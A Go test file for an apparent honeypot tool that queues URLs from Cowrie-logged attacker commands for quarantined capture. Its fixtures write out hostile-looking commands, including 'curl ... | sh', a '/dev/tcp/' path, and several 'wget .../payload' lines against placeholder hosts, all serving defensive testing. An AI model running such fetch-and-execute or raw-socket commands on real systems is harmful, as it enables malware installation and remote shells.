package capture

import (
	"context"
	"database/sql"
	"fmt"
	"io"
	"net/http"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/networkshard/shardlure/internal/config"
	"github.com/networkshard/shardlure/internal/store"
	"github.com/networkshard/shardlure/pkg/models"
)

type queueTransport func(*http.Request) (*http.Response, error)

func (f queueTransport) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestCommandCaptureOnlyEnqueues(t *testing.T) {
	st, err := store.Open(filepath.Join(t.TempDir(), "queue.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	if err := st.AppendEventsAndUpsertActorsAgg([]*models.Event{{TS: time.Now(), Source: models.SourceCowrie, Kind: models.KindCommand, SrcIP: "8.8.8.8", Command: "wget http://127.0.0.1/payload"}}, nil); err != nil {
		t.Fatal(err)
	}
	r := NewRunner(st, config.Config{DataDir: t.TempDir()})
	r.fetch.TestLoopback = true
	calls := 0
	r.fetch.Client = &http.Client{Transport: queueTransport(func(req *http.Request) (*http.Response, error) {
		calls++
		return &http.Response{StatusCode: 200, Body: io.NopCloser(strings.NewReader("payload")), Header: make(http.Header)}, nil
	})}
	n, err := r.fetchFromCommands(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if calls != 0 {
		t.Fatalf("ingest discovery performed %d network requests", calls)
	}
	if n != 1 {
		t.Fatalf("queued %d, want 1", n)
	}
	due, err := st.DueArtifactCaptures(time.Now(), 10, 5)
	if err != nil || len(due) != 1 {
		t.Fatalf("durable queue=%v error=%v", due, err)
	}
	w := NewArtifactWorker(st, r.fetch, 5, time.Minute)
	w.tick(context.Background())
	if calls != 1 {
		t.Fatalf("worker network calls=%d", calls)
	}
	rows, err := st.ListRecentArtifacts(10)
	if err != nil || len(rows) != 1 || rows[0].Status != "fetched" || rows[0].LastSuccessfulFetchAt.IsZero() {
		t.Fatalf("completed artifacts=%+v error=%v", rows, err)
	}
}

func TestFailedDownloadQueuesExactCowrieURLOnlyWhenEnabled(t *testing.T) {
	st, err := store.Open(filepath.Join(t.TempDir(), "failed.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	now := time.Now().UTC().Truncate(time.Second)
	const target = "http://example.test/a;v=1?x=%7C&signed=token!"
	failed := &models.Event{
		TS: now, Source: models.SourceCowrie, Kind: models.KindFileDown,
		SrcIP: "192.0.2.1", SessionID: "s1", ActorID: "cowrie:a", Command: target,
		Raw: `{"eventid":"cowrie.session.file_download.failed","url":"http://example.test/a;v=1?x=%7C\u0026signed=token!"}`,
	}
	if err := st.InsertEvent(&models.Event{TS: now, Source: models.SourceCowrie, Kind: models.KindCommand, Command: "wget example.test/a"}); err != nil {
		t.Fatal(err)
	}
	if err := st.InsertEvent(failed); err != nil {
		t.Fatal(err)
	}
	cfg := config.Config{DataDir: t.TempDir()}
	cfg.Capture.Enabled = true
	poll := func() {
		t.Helper()
		r := NewRunner(st, cfg)
		defer r.Close()
		if _, err := r.Poll(context.Background()); err != nil {
			t.Fatal(err)
		}
	}
	poll()
	if due, err := st.DueArtifactCaptures(now, 10, 5); err != nil || len(due) != 0 {
		t.Fatalf("quarantine disabled: due=%v err=%v", due, err)
	}
	cfg.Capture.QuarantineFetch = true
	poll()
	rows, err := st.ListRecentArtifacts(10)
	if err != nil || len(rows) != 1 {
		t.Fatalf("queued=%+v err=%v", rows, err)
	}
	a := rows[0]
	if a.URL != target || a.Status != "pending" || a.Origin != "quarantine_fetch" ||
		a.SrcIP != failed.SrcIP || a.SessionID != failed.SessionID || a.ActorID != failed.ActorID || !a.TS.Equal(now) {
		t.Fatalf("wrong failed-download evidence: %+v", a)
	}
	if err := st.WithTx(func(tx *sql.Tx) error {
		var state, reason string
		if err := tx.QueryRow("SELECT state,reason FROM capture_file_jobs WHERE event_id=?", failed.ID).Scan(&state, &reason); err != nil {
			return err
		}
		if state != store.FileCaptureRejected || reason != store.FileCaptureInvalidSource {
			return fmt.Errorf("file job changed: %s/%s", state, reason)
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
}

func TestFailedDownloadDiscoveryRejectsUnrelatedEvents(t *testing.T) {
	st, err := store.Open(filepath.Join(t.TempDir(), "unrelated.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	const target = "https://example.test/a"
	raw := func(u string) string {
		return fmt.Sprintf(`{"eventid":"cowrie.session.file_download.failed","url":%q}`, u)
	}
	for _, e := range []*models.Event{
		{Source: models.SourceJournal, Kind: models.KindFileDown, Command: target, Raw: raw(target)},
		{Source: models.SourceCowrie, Kind: models.KindFileUp, Command: target, Raw: raw(target)},
		{Source: models.SourceCowrie, Kind: models.KindConnect, Command: target, Raw: raw(target)},
		{Source: models.SourceCowrie, Kind: models.KindFileDown, Command: target, Raw: `{"eventid":"cowrie.session.file_download","url":"https://example.test/a"}`},
		{Source: models.SourceCowrie, Kind: models.KindFileDown, Command: target, Raw: `{"eventid":"cowrie.session.file_download.failed"}`},
		{Source: models.SourceCowrie, Kind: models.KindFileDown, Command: target, Raw: raw(target + "/clipped")},
		{Source: models.SourceCowrie, Kind: models.KindFileDown, Command: target, Raw: raw(target) + "invalid"},
		{Source: models.SourceCowrie, Kind: models.KindFileDown, Filename: "local", Command: target},
	} {
		e.TS = time.Now()
		if err := st.InsertEvent(e); err != nil {
			t.Fatal(err)
		}
	}
	for _, u := range []string{"wget " + target, target + " " + target, "file:///tmp/a", "/dev/tcp/example.test/80", "http:///a", target + strings.Repeat("a", 65536)} {
		if err := st.InsertEvent(&models.Event{TS: time.Now(), Source: models.SourceCowrie, Kind: models.KindFileDown, Command: u, Raw: raw(u)}); err != nil {
			t.Fatal(err)
		}
	}
	n, err := st.DiscoverCommandArtifacts(context.Background(), 100, ExtractURLs)
	if err != nil || n != 0 {
		t.Fatalf("unrelated events queued=%d err=%v", n, err)
	}
}

func TestFailedDownloadDedupPreservesCommandLease(t *testing.T) {
	st, err := store.Open(filepath.Join(t.TempDir(), "lease.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	now := time.Now().UTC().Truncate(time.Second)
	const target = "https://example.test/b"
	if err := st.InsertEvent(&models.Event{TS: now, Source: models.SourceCowrie, Kind: models.KindCommand, Command: "curl " + target + "|sh"}); err != nil {
		t.Fatal(err)
	}
	if n, err := st.DiscoverCommandArtifacts(context.Background(), 10, ExtractURLs); err != nil || n != 1 {
		t.Fatalf("command discovery=%d err=%v", n, err)
	}
	if err := st.ClaimArtifactCapture(target, now, now.Add(time.Minute), 0); err != nil {
		t.Fatal(err)
	}
	later := now.Add(time.Second)
	if err := st.InsertEvent(&models.Event{TS: later, Source: models.SourceCowrie, Kind: models.KindFileDown, Command: target,
		Raw: `{"eventid":"cowrie.session.file_download.failed","url":"https://example.test/b"}`}); err != nil {
		t.Fatal(err)
	}
	if n, err := st.DiscoverCommandArtifacts(context.Background(), 10, ExtractURLs); err != nil || n != 0 {
		t.Fatalf("duplicate discovery=%d err=%v", n, err)
	}
	rows, err := st.ListRecentArtifacts(10)
	if err != nil || len(rows) != 1 || rows[0].Status != "capturing" || !rows[0].LastSeenAt.Equal(later) || !rows[0].FirstObservedAt.Equal(now) {
		t.Fatalf("duplicate observation mishandled: %+v err=%v", rows, err)
	}
	if due, err := st.DueArtifactCaptures(later, 10, 5); err != nil || len(due) != 0 {
		t.Fatalf("lease lost: due=%v err=%v", due, err)
	}
}

func TestCommandDiscoverySurvivesBurstAndRestart(t *testing.T) {
	dbPath := filepath.Join(t.TempDir(), "burst.db")
	st, err := store.Open(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { st.Close() }()
	now := time.Now()
	var events []*models.Event
	for i := 0; i < 4205; i++ {
		events = append(events, &models.Event{TS: now.Add(time.Duration(i) * time.Second), Source: models.SourceCowrie, Kind: models.KindCommand, Command: fmt.Sprintf("wget https://example.com/payload-%d", i)})
	}
	if err := st.AppendEventsAndUpsertActorsAgg(events, nil); err != nil {
		t.Fatal(err)
	}
	total := 0
	for i := 0; i < 4; i++ {
		r := NewRunner(st, config.Config{DataDir: t.TempDir()})
		n, err := r.fetchFromCommands(context.Background())
		if err != nil {
			t.Fatal(err)
		}
		total += n
		if err := st.Close(); err != nil {
			t.Fatal(err)
		}
		st, err = store.Open(dbPath)
		if err != nil {
			t.Fatal(err)
		}
	}
	if total != 4205 {
		t.Fatalf("queued %d of 4205 burst commands across restarts", total)
	}
	// A backfilled command has an older event timestamp but a new durable ID.
	if err := st.AppendEventsAndUpsertActorsAgg([]*models.Event{{TS: now.Add(-time.Hour), Source: models.SourceCowrie, Kind: models.KindCommand, Command: "wget https://example.com/late-arrival"}}, nil); err != nil {
		t.Fatal(err)
	}
	r := NewRunner(st, config.Config{DataDir: t.TempDir()})
	n, err := r.fetchFromCommands(context.Background())
	if err != nil || n != 1 {
		t.Fatalf("late arrival queued=%d err=%v", n, err)
	}
}

func TestCommandDiscoveryRollsBackQueueAndCursor(t *testing.T) {
	st, err := store.Open(filepath.Join(t.TempDir(), "atomic.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	var events []*models.Event
	for _, name := range []string{"first", "reject"} {
		events = append(events, &models.Event{TS: time.Now(), Source: models.SourceCowrie, Kind: models.KindCommand, Command: "wget https://example.com/" + name})
	}
	if err := st.AppendEventsAndUpsertActorsAgg(events, nil); err != nil {
		t.Fatal(err)
	}
	if err := st.WithTx(func(tx *sql.Tx) error {
		_, err := tx.Exec(`CREATE TRIGGER reject_discovery BEFORE INSERT ON artifacts WHEN NEW.url='https://example.com/reject' BEGIN SELECT RAISE(ABORT,'injected queue failure'); END`)
		return err
	}); err != nil {
		t.Fatal(err)
	}
	r := NewRunner(st, config.Config{DataDir: t.TempDir()})
	if _, err := r.fetchFromCommands(context.Background()); err == nil {
		t.Fatal("queue failure swallowed")
	}
	rows, err := st.ListRecentArtifacts(10)
	if err != nil || len(rows) != 0 {
		t.Fatalf("partial discovery committed: %+v %v", rows, err)
	}
	if err := st.WithTx(func(tx *sql.Tx) error { _, err := tx.Exec(`DROP TRIGGER reject_discovery`); return err }); err != nil {
		t.Fatal(err)
	}
	n, err := r.fetchFromCommands(context.Background())
	if err != nil || n != 2 {
		t.Fatalf("retry queued=%d err=%v", n, err)
	}
}

func TestPollKeepsCowrieFileCaptureRunningWhenCommandQueueFails(t *testing.T) {
	st, r := newGatedRunner(t)
	r.cfg.Capture.QuarantineFetch = true
	now := time.Now().UTC()
	const target = "https://example.test/inert"
	name := writeDownload(t, r, []byte("inert Cowrie observation"))
	for _, event := range []*models.Event{
		{TS: now, Source: models.SourceCowrie, Kind: models.KindCommand, Command: "wget " + target},
		{TS: now, Source: models.SourceCowrie, Kind: models.KindFileDown, Filename: name, SHA256: name},
	} {
		if err := st.InsertEvent(event); err != nil {
			t.Fatal(err)
		}
	}
	if err := st.WithTx(func(tx *sql.Tx) error {
		_, err := tx.Exec(`CREATE TRIGGER reject_remote_queue BEFORE INSERT ON artifacts WHEN NEW.origin='quarantine_fetch' BEGIN SELECT RAISE(ABORT,'inert database rejection'); END`)
		return err
	}); err != nil {
		t.Fatal(err)
	}
	_, err := r.Poll(t.Context())
	if err == nil {
		t.Fatal("command discovery failure was not reported")
	}
	if n := countEvidence(t, filepath.Join(r.fetch.EvidenceDir, "cowrie")); n != 1 {
		t.Fatalf("archived %d independent Cowrie files, want 1", n)
	}
	if strings.Contains(err.Error(), "inert database rejection") {
		t.Fatalf("reported raw database detail: %v", err)
	}
	if jobs, err := st.ClaimFileCaptures(t.Context(), time.Now(), 1, time.Minute); err != nil || len(jobs) != 1 {
		t.Fatalf("durable Cowrie jobs=%+v err=%v", jobs, err)
	}
	if err := st.WithTx(func(tx *sql.Tx) error {
		_, err := tx.Exec(`DROP TRIGGER reject_remote_queue`)
		return err
	}); err != nil {
		t.Fatal(err)
	}
	if n, err := r.Poll(t.Context()); err != nil || n != 1 {
		t.Fatalf("command discovery recovery queued=%d err=%v", n, err)
	}
}
